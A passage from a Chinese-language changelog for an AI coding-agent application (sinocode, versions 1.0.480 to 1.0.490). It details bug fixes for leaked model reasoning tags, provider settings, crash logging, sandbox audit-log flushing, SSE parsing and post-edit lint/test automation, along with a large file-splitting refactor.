  慢思考不再是失败条件；端点真死时仍会在 `PROBE_BUDGET_SECS`（60s）预算内快速报错。
- 首块之后再给一段 `PROBE_DRAIN_SECS`（10s）排空预算，只为凑出 ≤80 字的可读回复摘录；
  排空阶段的超时或中断**一律按成功处理**，不因此翻转为失败。
- 回复文本为空时回显「连接成功（模型已响应，未返回文本内容）」，而非误判失败。

新增 `ChatStreamChunk` 导入与 `chunk_text` 局部闭包（拼接 `choices[].delta.content`）。

#### 2｜验证

- `cargo check -p sinocode-gui`：编译通过，无新增告警。

## [1.0.489] — 2026-10-19

### 编辑自定义提供商时，明文 API Key 不回填、且被默认切到「环境变量」模式

现象：用明文 API Key 添加的自定义提供商，点「编辑」时对话框默认选中「使用环境变量」
（变量名输入框还是空的），再切回明文模式后 API Key 框也是空的——虽然后端其实一直
保留着原来的 key，但 UI 上用户看不到，被迫重输一遍才能保存。

#### 1｜修复

`gui/src/components/Settings.tsx` `openEditProviderDialog`：

- 「是否存有明文 key」的判定由 `!!(a ?? b)` 改为取原始值后 `trim()`、长度 > 0 才算有——
  历史数据中 `api_keys` 里可能存着「键在但值是空串」的脏数据，`!!` 会把空串误判为
  「没有 key」，从而默认错误地切到环境变量模式；
- 有非空明文 key 时，把该 key 直接回填进表单 `api_key` 字段，用户切到明文模式就能看到
  原 key，不用再重输（后端保存链路本就支持「留空则保留原 key」，但 UI 上看不见等于不可用）；
- 展示优先级保持：只要该提供商条目配了 `api_key_env`（env 名非空），一律默认显示
  「环境变量」模式，即使同时存有明文 key。

#### 2｜验证

- `npx tsc --noEmit` 通过，无类型错误；
- `npm run build`（GUI 前端）构建成功；
- 保存链路核对：明文模式传回非空 key 正常写入 `api_keys`；留空则后端
  `upsert_provider` 保留旧 key，行为不变。

## [1.0.488] — 2026-10-19

### 子代理正文同样剥离模型自造的推理块（1.0.487 的漏覆盖路径）

1.0.487 切断了主循环四条泄露路径，但复核 `subagent` 时发现第五条：子代理把模型正文
**原样**写进自己的上下文并交回父代理，主循环的清洗一行都没接过去。同一条推理原文因此
有两个新出口——子代理自身的历史（下一轮继续模仿）与父代理上下文（`tool_result` 里带毒，
污染面比单会话更大）。

#### 1｜修复

`run_subagent` 主循环的正文入口 `impl_loop.rs` 里 `let mut text = content.as_text();`
改为先过 `AgentLoop::strip_self_authored_reasoning_blocks`。这是子代理本轮正文唯一的入口：
下方的历史 push、`tool_calls.is_empty()` 的最终返回、触顶时的结论保全（`collect_partial_findings`）
三条路全从同一个 `text` 流出，改一处即全覆盖。剥离排在 `reconcile_text_tool_call` 之前：
私有推演里若混进协议标签，不该进工具调用解析器。

#### 2｜验证

- 新增端到端回归 `subagent::tests::part1::test_self_authored_reasoning_block_not_returned_to_parent`：
  Mock provider 返回「`<system-reasoning>` 推演 + 正常结论」，断言 `execute` 判成功、
  父代理收到的 `output` 既无 `system-reasoning` 也无推演原文「先查」，且正常结论保留。
- `cargo test --workspace --no-fail-fast`：3,453 passed / 0 failed / 22 ignored
- `cargo clippy --workspace --all-targets --no-deps -- -D warnings`：exit 0，无豁免
- 文件体积棘轮：431 个文件通过；本轮新增代码 rustfmt 零差异

## [1.0.487] — 2026-10-19

### 模型自造 `<system-reasoning>` 推理块泄露到正文；仪表盘补右上角关闭按钮

现象：GUI 回复正文顶部出现一整段模型的内部推演，被 `<system-reasoning>…</system-reasoning>`
包裹（实证会话 `session_202610180812318700000` 的 message 38（20:45）与 message 48（20:55），
同日 15:35 还有同一形状的 `<thinking>Precheck done…</thinking>` 一次）。这些文本既不是
`reasoning_content`（该字段在这两条消息上根本不存在），也不是应用生成的，而是模型把私密
思考直接写进了 `delta.content`。

#### 1｜根因：标签族白名单缺项 + 泄露内容反哺提示词

应用内部有一套「确定性标记」约定（注入用的 `<system-reminder>`、总结用的
`<summary-start>`），模型在上下文里反复看到它们，弱模型会**模仿这套语法自造标签**——
`<system-reasoning>` 就是把 `<system-reminder>` 与自己的推理拼出来的产物。

而既有清洗链路对该标签族零覆盖，泄露内容因此沿四条路径扩散：

- `strip_empty_link_refs`（写历史统一入口）只认 `summary`/空链接/JS 泄漏，不认推理块 →
  推理原文写进对话历史，下一轮继续被模仿（反馈循环）；
- `detect_output_anomaly` 的自造标签门控只查 `<system-reminder` → 整轮只有推演的回复
  被当作正常输出放行；
- `step_decide` 两处 `InferenceComplete.content` 直接透传原文 → TUI 打印、GUI 渲染与
  `sessions/*.json` 事件流同时带毒；
- `memory.auto_capture` 把最终回复原样沉淀 → `.sinocode/memory/MEMORY.md` 里留下
  一条完整的 `<system-reasoning>` Decision 条目，而记忆会被检索注入后续提示词。

#### 2｜修复

- 新增 `AgentLoop::strip_self_authored_reasoning_blocks`：剥离 `<system-reasoning>` /
  `<thinking>` / `<reasoning>` 成对块，语义对齐既有的 `strip_system_reminder_blocks`
  （大小写不敏感、开标签可带属性、有开无合时该块视为持续到文末）。复用
  `mask_code_regions` 做**代码围栏与行内代码感知**，讲解 JSX/提示词格式时反引号内的
  `<thinking>` 示例原样保留；同前缀标签（`<thinkingNote>`）不误伤。
- 挂进写历史统一入口 `strip_empty_link_refs` 的首步，一处覆盖会话历史、`sessions/*.json`
  持久化与 `auto_capture` 记忆沉淀三条路径。
- `step_decide` 的两处 `InferenceComplete`（工具调用轮 / 最终轮）事件正文改为剥离后发送；
  `content` 本身保留原文，异常检测与 Goal Gate 仍在完整输出上判定。
- `detect_output_anomaly` 新增 `"fake_reasoning"` 分支（剥离推理块后剩余实质内容 <30 字符
  即命中），并在 `handle_text_ngram_recovery` 配一条定向纠正提示，与既有
  `fake_reminder` / `prompt_echo` 共用输出异常恢复预算。
- 前端 `stripSummaryMarkers`（所有 assistant 正文渲染路径的统一出口）增加同样的剥离：
  覆盖流式阶段（推理块未闭合时按持续到文末隐藏，用户不会先看到推理原文再看答案）
  与修复前已落盘的旧会话重载。

#### 3｜验证

`cargo test -p sinocode-core --lib` 2063 passed / 0 failed（含 4 条按真实泄露正文形状新写的
单测：成对剥离、大小写与属性变体、未闭合、围栏与同前缀不误伤、写历史继承、
`fake_reasoning` 判定）；`npx vitest run`（gui）356 passed / 1 skipped；
`rustfmt --check` 对新增代码零 diff（仅余仓库存量噪音）。

#### 4｜仪表盘右上角关闭按钮（v1.0.486 迁移遗留补齐）

现象：v1.0.486 把仪表盘入口从工具栏迁到帮助菜单后，仪表盘本体头部右侧只剩刷新按钮，
进入仪表盘后无法就地返回编辑器，只能再打开帮助菜单点一次「返回编辑器」。

修复：`Dashboard.tsx` 新增可选 `onClose` 属性，头部右侧在原刷新按钮旁并排渲染
`FiX` 关闭按钮（仅在宿主传入 `onClose` 时出现，独立全屏用法不受影响）；
`Layout.tsx` 传入 `() => setDashboardVisible(false)`；`Dashboard.test.tsx` 补关闭按钮
存在性与点击回调断言。

## [1.0.486] — 2026-10-18

### GUI 修复：模型选择器同名模型同时选中、仪表盘入口迁移

#### 1｜模型选择器同名模型同时选中

现象：聊天框下方模型下拉框中，若多个提供商配置了同名模型（如两个提供商都有
`gpt-4o`），选中其中一个时，所有同名模型项会同时显示高亮和勾选标记。

根因：选中判断仅按模型名比较（`model === selectedModel`），同名模型跨分组时
全部命中。

修复：引入 `selectedModelProvider` 状态，将选中标识升级为「模型名 + 提供商」
联合唯一标识。用户点击时记录所属分组；从配置恢复默认模型时，定位到第一个
包含该模型的提供商；高亮与勾选条件改为模型名和提供商同时匹配。

#### 2｜仪表盘入口迁移

将标题栏工具栏最左侧的仪表盘按钮（`FiGrid` 图标）迁移至帮助菜单顶部作为
独立菜单项，前缀 `FiGrid` 图标，文案随状态切换（`打开仪表盘` / `返回编辑器`）。
点击后先收起菜单再切换视图，与菜单内其他项的交互惯例一致。

#### 3｜环境变量 Provider 编辑时变量名丢失、测试失败

现象：通过环境变量配置的 LLM Provider，在设置页点「编辑」时环境变量名一栏为空，
连接测试失败；必须重新手填环境变量名才能测试和保存，保存时还会把原有变量名清空。

根因：`list_configured_providers` 返回的 `ConfiguredProviderInfo` 结构体没有
`api_key_env` 字段，前端编辑对话框读不到持久化的变量名，`use_env` 模式下
`api_key_env` 恒为空串——测试回退到 `${TYPE}_API_KEY` 的默认名（自定义变量名必然
找不到），保存时又把空串写回，显式清空了 `api_key_env`。

修复：
- 后端 `ConfiguredProviderInfo` 增加 `api_key_env` 字段，两处构造点均透传配置中的值。
- 前端 `Settings.tsx` 四处提供商类型声明补齐 `api_key_env?: string`，
  `openEditProviderDialog` 改用类型化字段读取，去掉 `as any`。

#### 4｜验证

`npx tsc --noEmit` 无错误；`npm run build` 生产构建通过（22.19s）；
`cargo check -p sinocode-gui` 通过。

## [1.0.485] — 2026-10-18

### 文件变动条行数归零：写前基线改为跨进程持久化

现象：任务结束后文件变动条仍列出被改文件，但 `+N/-M` 徽标不显示（行数为 0/0），
即使本次确实改了几十行。v1.0.470 修过的是「改几行却显示 +7524/-7524」的反向问题，
本版修的是它的另一面——统计彻底退化为 0。

#### 1｜根因：写前基线只活在内存里

行数统计依赖写操作**执行前**捕获的"写前内容"（`session_baselines`），而
`session_changes`（文件变动列表）是会落盘的。App 重启后：

1. 变动列表从 `session_changes.json` 恢复，条目仍在；
2. 写前基线随旧进程内存消失；
3. `record_session_change` 只在「首次记录」时捕获基线，恢复出来的条目
   `first_record=false`，永远不会补捕；
4. 回退路径也救不回来：基线检查点已被容量上限 GC，而改动提交后
   `git HEAD` 与工作区内容相同，diff 判定为 Unchanged。

最终 `get_session_changes` 返回 0/0，前端 `LineCountBadge` 在 0/0 时隐藏，
于是"改了文件但没有任何增删提示"。

#### 2｜修复

- 写前基线持久化到检查点目录下的 `session_baselines.json`，与
  `session_changes.json` 同生命周期；App 启动时恢复并规范化路径键。
- `record_session_change` 对「记录已存在但内存无基线」的条目，在本次写入前
  补捕一次写前内容——覆盖旧版本遗留数据（基线文件尚不存在）的情况。
- `remove_session_change` / `clear_session_changes` 同步清理基线，避免文件
  被接受/还原后旧基线残留，下一轮写入时被误当作"写前内容"造成行数串味。
- 顺带修正 `count_diff_lines`：`Insert`/`Delete` 操作原先按 op 计 1 行，
  连续插入/删除 N 行只统计成 1 行；改为按 range 长度累加，行数与
  unified diff 展示一致。

#### 3｜验证

`cargo test -p sinocode-core --lib` 全量 2059 项通过；新增两项回归：
`test_session_baseline_persists_across_restart`（模拟重启后仍能算出行数）、
`test_restored_change_recaptures_missing_baseline`（旧数据缺基线时写前补捕）。

## [1.0.484] — 2026-10-18

### GUI 闪退取证通道：让下一次崩溃查得出来

本版**只做取证插桩，不改任何业务逻辑**。起因是 2026-10-18 09:58 一次 GUI 闪退：
窗口瞬间整体消失、无错误对话框，事后翻遍日志拿不到一条与崩溃现场有关的记录。
这一版把「查不到」这件事本身修掉，下一次闪退可以直接从 `crash.log` 定性。

#### 1｜那次闪退能查到什么、查不到什么

时间线是确定的：09:58:02 最后一次 LLM 调用 → 09:58:49 会话落盘（末条为用户输入
「继续」）→ 09:58:51 进程消失。已逐项排除：自动更新、用户点击关闭、单实例接管、
Job Object 误杀子进程树、WER 记录的原生崩溃（ReportArchive 只有 llama-server 的
`0xc0000409`，没有 sinocode）。

之所以事后无证据，是三条通道同时失效：

1. release 构建带 `#![cfg_attr(not(debug_assertions), windows_subsystem = "windows")]`，
   stderr 全部丢失——panic 文本、runtime 的 `memory allocation failed` 都看不见；
2. tracing 文件层默认 `EnvFilter = "error"`，且只覆盖「Rust panic」这一种死法。
   `abort()`、栈溢出、原生访问违例、被外部终止都不经过 panic hook；
3. 旧 panic hook 的注释写着「写入 crash.log」，但实现里**没有任何写文件的代码**。

另外 `crash_recovery::mark_active/mark_closed` 从未被 GUI 调用过，
`~/.sinocode/active_pids/` 目录压根不存在——「上次是否异常退出」的检测一直是空转。

#### 2｜新增 `crash_log`：与 tracing 完全解耦的同步落盘通道

`gui/src-tauri/src/crash_log.rs`，落盘 `%APPDATA%\sinocode\logs\crash.log`
（与 tracing 日志同目录，便于对照；测试可用 `SINOCODE_CRASH_LOG_DIR` 覆盖）。
超过 4MB 改名为 `crash.log.old` 保留一份旧档。

崩溃场景下的安全性约束：

- `write_line` 走 `io::Write::write_fmt` 直落常驻 `File` 句柄，格式化过程**不做堆
  分配**（不能在最坏情况下再依赖分配器）；
- 每行写完立即 `flush`——进程可能在下一微秒被 abort，缓冲留着等于没写；
- 重入标志：通道内部再触发一次写入时直接丢弃后到的，绝不自锁死；
- 互斥锁中毒后仍继续写（`PoisonError::into_inner`）；
- `init()` 之后不再做路径解析；init 失败静默降级为「无 crash.log」，不影响启动。

#### 3｜覆盖的事件与判读表

启动最早期（tracing 就绪前后均可）记录 `START`（pid/version/exe），随后
`PREVIOUS_CRASH`（`find_crashed_sessions` 结果）、`mark_active`，并起一条 30 秒
心跳线程（裸 std 线程，不用 tokio——runtime 可能先于退出流程被丢弃）记录
`HEARTBEAT`，含 `commit_avail_mb` / `commit_total_mb` / `phys_avail_mb`。
panic hook 改为真实写入 `PANIC` + `PANIC_BACKTRACE`（截断 6000 字符）。
主链改用 `.build()` + `app.run(callback)`，记录 `WINDOW_CLOSE_REQUESTED`、
`WINDOW_DESTROYED`、`EXIT_REQUESTED`、`EXIT`，正常退出时 `mark_closed`；
构建期失败记 `BUILD_ERROR` 后退出。

| `crash.log` 尾部 | 结论 |
| --- | --- |
| 有 `EXIT`/`EXIT_REQUESTED`，无 `PANIC` | 不是崩溃：Tauri 因最后一个窗口销毁自行收尾（查 WebView2 子进程） |
| 停在 `HEARTBEAT` 且 `commit_avail_mb` 持续走低 | 提交内存耗尽导致分配失败 `abort()` |
| 停在 `HEARTBEAT` 但水位正常 | 原生崩溃或被外部终止（panic hook 收不到），需要 minidump 路线 |
| 有 `PANIC` + `PANIC_BACKTRACE` | Rust panic，栈直接给出文件行号 |
| 下次启动出现 `PREVIOUS_CRASH` | 上一次确实异常退出，附死掉的 pid 与启动时间 |

同时修掉一处顺序缺陷：panic hook 原先装在启动流程中段，早于它的失败（参数解析、
AppState 构建）无人记录；现移到 `crash_log::init()` 之后立即安装。

#### 4｜已知限制（如实说明）

- **无法注册 alloc-error hook**：`std::alloc::set_alloc_error_hook` 在本机
  `stable-x86_64-pc-windows-gnu` 上仍是 unstable feature（E0658）。提交内存水位只是
  OOM 的**代理指标**，不是等价物。
- 原生访问违例与外部 `TerminateProcess` 仍只能靠「停在 HEARTBEAT、无 EXIT」做排除法
  定性；要精确到栈需要后续引入 minidump（`minidump-writer` / SetUnhandledExceptionFilter）。
- `EXIT` / `EXIT_REQUESTED` 两条记录未做端到端实测：关闭确认对话框需要鼠标点击，
  自动化无法完成。代码路径编译通过并单测覆盖写通道本身。
- 进程内已存在 `SetErrorMode(SEM_NOGPFAULTERRORBOX)`，故障报告 UI 被抑制，因此闪退
  时不会出现 Windows 错误对话框——这与观察到的「窗口瞬间消失」一致。

#### 5｜验证

- 实测签名（本机连续三轮启动/关闭）：`START`、
  `HEARTBEAT up=30s commit_avail_mb=12116 commit_total_mb=61353 phys_avail_mb=12182`、
  `PREVIOUS_CRASH mark=gui dead_pid=…`、`WINDOW_CLOSE_REQUESTED label=main`、
  `PANIC` + `PANIC_BACKTRACE`（用临时探针触发，验证后已删除），以及残留的
  `active_pids/gui.pid` 被下次启动正确识别。
- `crash_log` 新增单测：验证记录**同步落盘**（未 flush 则断言行数失败）。
- `cargo clippy --workspace --all-targets --no-deps -- -D warnings`：通过，且不再需要
  上一版对 `if_same_then_else` / `doc_lazy_continuation` 的豁免（随版清理）。
- `cargo test --workspace`：3,446 passed / 0 failed / 19 ignored（32 个测试套件）。
- GUI：`vitest run` 351 passed / 1 skipped；`tsc --noEmit` 通过；`vite build` 通过。
- 体积门禁：`scripts/check-file-sizes.ps1` 通过（430 个文件，0 超限，10 个 3,000+ 预警）。

## [1.0.483] — 2026-10-18

### 巨型文件拆分工程：8 个 6k–34k 行源文件改为模块树，并引入文件体积门禁

本版主体是**纯结构性重构（move-only）**：不改变公共 API、Tauri invoke 契约、
CLI 参数与运行时行为。8 个长期超过 6,000 行的文件被拆分为约 110 个职责单一的
模块，单文件最大行数从 34,460 降到 4,718（`Settings.tsx`，未在本次拆分范围）。
随版另包含 4 处此前已完成但未发布的缺陷修复（见第 4 节）。

#### 1｜拆分结果

| 原文件 | 原行数 | 拆分后 |
| --- | --- | --- |
| `crates/sinocode-core/src/agent.rs` | 34,460 | `agent/mod.rs` 4,066 + 19 个子模块（run_loop / step_infer / tool_execution / async_tools 等） |
| `crates/sinocode-tools/src/executor.rs` | 19,477 | `executor/mod.rs` 856 + 13 个子模块（read_file / write_edit / run_command / mcp 等） |
| `gui/src-tauri/src/lib.rs` | 12,708 | `lib.rs` 1,670 + `state/events/dto/persistence` + `commands/` 21 个命令模块 |
| `crates/sinocode-core/src/context.rs` | 9,976 | `context/mod.rs` 3,955 + compaction / prompt / digest / instructions / checkpoint / token_budget / tests |
| `crates/sinocode-cli/src/main.rs` | 9,731 | `main.rs` 1,058 + 8 个顶层模块 + `repl/` 6 个模块 |
| `crates/sinocode-models/src/provider.rs` | 6,791 | `provider/mod.rs` 94 + 10 个适配器/传输/类型模块 |
| `crates/sinocode-core/src/subagent.rs` | 6,027 | `subagent/mod.rs` 1,022 + 7 个 impl 分块 + tests 两部分 |
| `gui/src/components/ChatPanel.tsx` | 6,508 | `ChatPanel.tsx` 4,191 + `chat/` 8 个组件模块 |

#### 2｜如何保证行为不变

- 每个文件拆分前先备份原文件；用词法分析定位花括号与 item 边界，再对生成结果做
  **逐字节校验**：原文件每个非空行都必须出现在新模块中，结构性改写只允许出现在
  模块头尾。CLI、subagent、ChatPanel 的校验报告均为「全非空行覆盖」。
- Rust 侧：类型、常量与模块声明留在 `mod.rs`，impl 按职责分块；跨块调用的私有
  方法仅提升为 `pub(super)`，对外可见性不变。子代理测试拆分只提升 4 个跨 part
  共享的测试辅助项，其余保持私有。
- GUI 侧：主组件函数体逐字节保留，仅新增 import 与 re-export；`ReasoningBlocks`
  的对外导入路径保持原样。所有 `#[tauri::command]` 名称与注册表不变。
- 全部既有测试原样通过；另用浏览器冒烟验证 ChatPanel 实际渲染与输入交互。

#### 3｜文件体积门禁（防回流）

- 新增 `scripts/check-file-sizes.ps1` 与 `scripts/file-size-baseline.json`：
  默认上限 6,000 行，基线阈值 5,000 行，采用 ratchet 策略——存量超限文件只能
  拆小、不能新增；每次拆分后运行 `-Update` 收紧基线。
- 当前状态：0 个受跟踪源文件超过 6,000 行；10 个 3,000+ 行预警文件（最大
  `Settings.tsx` 4,718 行）。基线文件已清空，今后新增超限文件会直接失败。

#### 4｜随版修复

1. **默认提供商被列表首个覆盖**（`config.rs`）：`add_provider` 会把首个注册项设
   为默认，导致 `general.default_provider` 被静默忽略。现改为配置的默认提供商
   已注册时无条件生效。
2. **headless 路由与交互模式不一致**（`headless.rs`）：`create_headless_router`
   是 `create_router` 的过时复制品，密钥读取缺少 Windows 注册表兜底（`setx`
   后新进程 401），且同样存在默认提供商被覆盖问题。现直接委托给
   `create_router`，两种模式共用同一实现。
3. **指数退避下溢 panic**（`agent_loop_improvements.rs`）：`attempt=0` 时
   `attempt as u32 - 1` 下溢，debug 构建 panic、release 构建回绕。改用
   saturating 运算并补回归测试。
4. **provider 子命令重复别名 panic**（`provider_cmd.rs`）：`visible_alias` 与
   clap 自动生成的变体命令名重复，触发 debug_assert。移除重复别名。

#### 5｜验证

- `cargo test --workspace`：3,445 passed / 0 failed / 19 ignored（32 个测试套件）。
- `cargo clippy --workspace --all-targets --no-deps -- -D warnings`：通过
  （对 `config.rs` 的 `if_same_then_else` 与 `headless.rs` 的
  `doc_lazy_continuation` 两处既有 WIP lint 显式豁免）。
- GUI：`vitest run` 351 passed / 1 skipped；`tsc --noEmit` 与 `vite build` 通过。
- 浏览器冒烟：ChatPanel 正常渲染、消息输入可用（Playwright + Tauri mock）。
- 体积门禁：`scripts/check-file-sizes.ps1` 通过（0 个文件超限）。

## [1.0.482] — 2026-10-17

### 会话取证驱动的修复：SSE 多行 data、压缩后子代理结论取回、provider 健康表污染

#### 1｜OpenAI SSE：同一事件的多条 `data:` 行按规范拼接

- **问题**：部分聚合网关会把一条消息拆成同事件内的多条 `data:` 行。旧解析器
  把每行当成独立事件逐条产出，违反 SSE 规范（多行应以 `\n` 拼接）；且遇到
  `[DONE]` 会清空同事件中尚未产出的载荷。结果是正文或工具参数被静默截断，
  界面表现为回答突然变短、工具调用参数不完整。
- **修复**：解析结果先入队、每次 poll 产出一条；先按规范拼接后解析，失败再逐条
  兜底（兼容在单事件内直接塞多条完整 JSON 的非标准网关）；`[DONE]` 只标记流结束，
  不再清空队列。
- **顺带修复**：旧逻辑在提取事件之后才判单次 poll 上限，第 100 个事件会随
  `Pending` 一起丢失；现改为先判上限再提取。
- 新增 3 条回归测试：多行拼接、单事件多 JSON、`[DONE]` 不丢载荷。

#### 2｜上下文折叠后保留子代理批次取回 id

- **问题**：压缩摘要只写「曾派发 run_subagents_parallel 共 N 次」，而承载
  `tool_call_id` 的 assistant(tool_calls) 消息已被折叠替换。模型拿不到任何取回键，
  随后调用 `read_tool_result` 只传 `intent` 而失败，已回填的子代理结论被弃用，
  只能重新派发或重新推导。
- **修复**：折叠前收集最近 3 个 `run_subagents_parallel` 的 `tool_call_id`
  （聚合结果正以该 id 落盘），在摘要中给出可复制的调用形式与 id 列表；
  无 id 可用时提示字面量 `"run_subagents_parallel"` 查询最近批次，
  并明确参数名必须是 `tool_call_id` 或 `id`。
- 新增折叠摘要回归测试，校验摘要包含取回 id 与调用形式。

#### 3｜provider 健康记账不再被模型名污染 / 重复计数

- **问题**：`chat_with_fallback` 在外层用**模型名**调用 `record_failure` /
  `record_success`，而健康表以**提供商名**为键；`chat_with_model` 内部其实已经
  按真实提供商名记账。外层调用既让每个模型名变成一条假 provider 记录，又会在
  确定性故障（内部已连记 3 次）后重复计数，使冷却时长翻倍；多候选场景下还可能
  把失败记到实际未失败的候选提供商头上。
- **修复**：删除外层重复记账，健康状态统一由 `chat_with_model` 按真实提供商名维护。

#### 4｜headless 两处静默失败改为显式失败

- 工具参数 JSON 解析失败时，原实现 `unwrap_or(json!({}))` 用空对象继续执行，
  可能造成非预期副作用；现在向模型回传解析错误并结束该工具调用，让模型修正参数。
- 流式响应块错误由 `warn` 提升为 `error`（默认过滤级别下可见），并在正文追加
  `[流式响应中断]`，避免中途断流被当成完整响应。

#### 验证

- `cargo test -p sinocode-models`：278 passed（含 3 条新增 SSE 回归）。
- `cargo test -p sinocode-core`：2056 + 59 + 13 + 5 passed（含新增折叠摘要回归）。
- `cargo check --workspace --all-targets` 通过。
- `cargo clippy -p sinocode-models -p sinocode-core -p sinocode-cli
  --all-targets -- -D warnings` 通过。

#### 影响面

- SSE 解析对标准网关行为不变；仅修正多行 data / 单事件多 JSON / `[DONE]` 同事件
  三种边界的丢失问题。
- 上下文摘要会多出少量固定文本与最近 3 个批次 id，折叠区间不变时字节稳定，
  不额外击穿前缀缓存。

## [1.0.481] — 2026-10-17

### 审计日志真正落盘 + 四个「编辑后自动检查」开关修复（Windows / Rust 项目上原本形同虚设）

#### 1｜审计日志：生产路径终于有落盘时机（兑现 1.0.480 的「有意未改」）

- **问题**：正常使用后 `sandbox_audit.jsonl`（Windows 默认在
  `%LOCALAPPDATA%\sinocode\sandbox\logs\`）始终为空。1.0.480 把
  `AuditLogger::flush()` 修成了幂等（同一条记录只写一次、被环形缓冲驱逐的条目也会写盘），
  但全仓**没有任何生产调用者**——`log()` 只往内存队列里放，进程退出即全部丢失。
  审计日志是安全证据，没有落盘时机等于功能不存在。
- **三层落盘**：
  1. `log()` 内联落盘：被拒绝或 `RiskLevel::High` 及以上的条目**立即** flush；
     普通条目在待写队列累计到 32 条时 flush。两次落盘之间最多只有 31 条低风险记录
     留在内存里，而不再是「整个进程生命周期」。
  2. 每轮 agent run 结束（成功 / 失败 / 超时 / panic）后由 GUI 持有共享 guard 的 Arc
     显式 flush；`agent.run()` 按值消费 `AgentLoop`，因此不能依赖 agent 自身的方法。
  3. 替换 `sandbox_guard` 之前先 flush：GUI 配置热重载、打开目录、
     `network_enabled` / `strict_mode` 热更新，以及 server 热重载——旧实现直接
     `*guard = SandboxGuard::new(...)`，会把旧 logger 的待写队列连同守卫一起丢弃。
     server 优雅关闭（SIGINT / SIGTERM）时也会在 abort 任务后落盘。
- GUI 的 `execute_tool`（不经 agent run 的直接工具执行）在安全检查后立即落盘。
- 写盘失败只告警、不清队列：条目留在 pending，下次重试；不会因一次磁盘错误静默丢证据。

#### 2｜四个自动检查开关：设置确实写进了配置，但执行侧有多处失效

先逐层核对（结论：UI → `set_config` → `get_config` → `AgentLoop` 配置 → 运行时判定
全部接通，没有死开关），再修执行侧缺陷：

- **JS/TS 项目在 Windows 上恒被跳过（影响 auto_lint / auto_test / auto_fix）**：
  `npm` / `npx` / `yarn` / `pnpm` 安装的是 `.cmd` / `.ps1` 脚本，而
  `tokio::process::Command::new("npx")` 走 `CreateProcess`，只会自动补 `.exe`。
  spawn 必然失败，反馈却写「请确认 linter 已安装」——用户工具装得好好的。
  现在 Windows 上这 4 个命令统一经 `cmd /C` 由 PATHEXT 解析。
- **超时被误报为「未安装」**：`run_command` 原来用 `Err(String)` 同时表示
  「启动失败」和「执行超时」，调用方无法区分。改为 `RunCommandError`
  （Spawn / Wait / Timeout），反馈按原因分别提示「请确认已安装」或
  「超时，不是代码错误」；`npx --no-install` 的 missing packages 输出也归为工具缺失。
- **Rust 项目的超时必然触发**：lint 60s、test 120s 对 `cargo clippy` /
  `cargo test` 明显不够，开关打开后总是「跳过」。调整为 lint 300s、test 600s、
  单文件格式化 60s。
- **`npx` 可能交互式安装**：lint / format 的 npx 调用补 `--no-install`，
  避免缺包时挂起等待输入，或在用户不知情时把包装进缓存。
- **auto_fix 会重写整个项目**：旧实现执行 `cargo fmt` / `prettier --write .` /
  `ruff format .` / `gofmt -w .`，一次编辑就可能产生大量与任务无关的格式 diff。
  现在只格式化**本次编辑的文件**；Rust 改为直接调用 `rustfmt`（`cargo fmt` 无法把
  作用域限定到单文件），edition 从最近的 `Cargo.toml` 读取，找不到时退回 2021。
- **auto_fix 在 linter 不可用时会白等两轮**：skipped（未安装 / 超时）与 passed
  一并结束修复循环，不再把 300s 超时翻倍成 600s。
- **auto_lint 跳过会连带禁用 auto_test**：原先只有 lint「通过」才跑测试，
  未安装 ruff 的 Python 项目因此永远测不到；现在 skipped 也视为不阻塞测试。
- `AgentLoopConfig` 的文档同步为真实行为（linter 只检查不改代码；auto_fix 才格式化）；
  `execute_review` 的「并行审查」注释改为「依次」（实现一直是串行，auto_review
  的接线本身经核对完整：设置 → SubagentManager → 事件 → 小结回写均可达）。

#### 验证

- `cargo test -p sinocode-sandbox --lib`：88 passed，新增审计自动落盘（紧急条目 /
  32 条阈值 / 幂等）回归测试。
- `cargo test -p sinocode-core post_edit::`：14 passed，新增工具缺失识别、
  edition 解析、格式化作用域、spawn 错误分类的回归测试。
- `cargo check -p sinocode-gui -p sinocode-server` 通过；
  `cargo clippy -p sinocode-sandbox -p sinocode-core -p sinocode-gui -p sinocode-server
  --all-targets -- -D warnings` 通过。
- `cargo test --workspace --no-fail-fast` 全绿。

#### 影响面

- 审计写盘发生在沙箱裁决的 guard 写锁内（`log()` 同步 await flush）。只在
  拒绝 / 高风险 / 每 32 条普通条目时发生，且写的是本地 JSONL；换来的是证据
  不再随进程退出丢失。
- Windows 上 JS 工具多一层 `cmd.exe`；非 Windows 行为不变。
- auto_fix 的格式化范围从「整个项目」收紧到「被编辑文件」——这是有意的行为变更，
  不会再出现「改一行代码、全仓被重排」。

## [1.0.480] — 2026-10-17

### 修复 2026-10-16 22:40 会话暴露的五类问题（DSML 乱码 / 任务假完成 / 缺必要参数 / 路径不同步）+ 审计日志重复落盘 + 22 处存量 clippy 告警 + 一个约 10% 概率翻红的断言

- **背景**（会话取证 `~/.sinocode/sessions/session_202610162240193770000`，模型
  `deepseek-ai/deepseek-v4.1-flash`，30 轮推理；下述消息序号按 **23:00 收尾快照 `.bak`**
  的 68 条计——现存 `.json` 之所以是 69 条，只是 10-17 08:59 重开会话时在前部插了一条
  `<session-context>` 快照，其余逐条对齐）：`<｜DSML｜ calls>` 残留片段以正文形式出现
  2 次（第 4、12 条消息，这两轮的原生 `tool_calls` 其实正常给出，`InferenceComplete`
  也把碎片发给了前端）；第 22 条消息里整段 `<｜DSML｜invoke name="run_command">…`
  以无 `tool_calls` 字段的纯文本落进历史；第 68 条（最后一条）把
  `<｜DSML｜调用 run_subagents_parallel>…` 当成 **Done 的 `output.Text`** 收尾（事件 334
  `InferenceComplete` 与 337 `Done` 同一段文本）—— 用户看到的「乱码」与「任务已完成」
  是同一根因的两面。
  另有一次 `edit_file` 想删除一段内容却省掉了 `new_str`（事件 304 发起、305 失败，
  模型下一轮改用「把下文包进 old_str」的写法才在 309 成功）。

#### 1｜DSML 解析器只认规范形状，三种真实漂移全部落空（任务假完成的根因）

- `parse_dsml_tool_call_format` 旧实现第一步就是 `text.find("<｜DSML｜tool_calls>")?`，
  随后用「必须带 `name="x"` 属性 + 精确闭标签」的正则，整条链没有一层容错。事故里
  模型的三种真实形状一个都不满足：外层标记整体缺失、标签名被本地化成
  `<｜DSML｜调用 X>`、参数写成 `<｜DSML｜parameter=tasks>`（无引号属性）或
  `<｜DSML｜parameter>intent>值`（名字漏在标签外的正文里）、闭合写成裸 `</｜DSML｜>`。
- 重写为「**规范化 + 复用**」：新增 `normalize_dsml_tags` 状态机，把 DSML 记号逐标签
  改写成通用 XML 标签（invoke / parameter 的开闭标签，标签名与属性写法一律归一），
  再交给已验证足够宽容的
  `parse_invoke_anchor_format`（复用既有容错逻辑，不再造第二套解析器）。
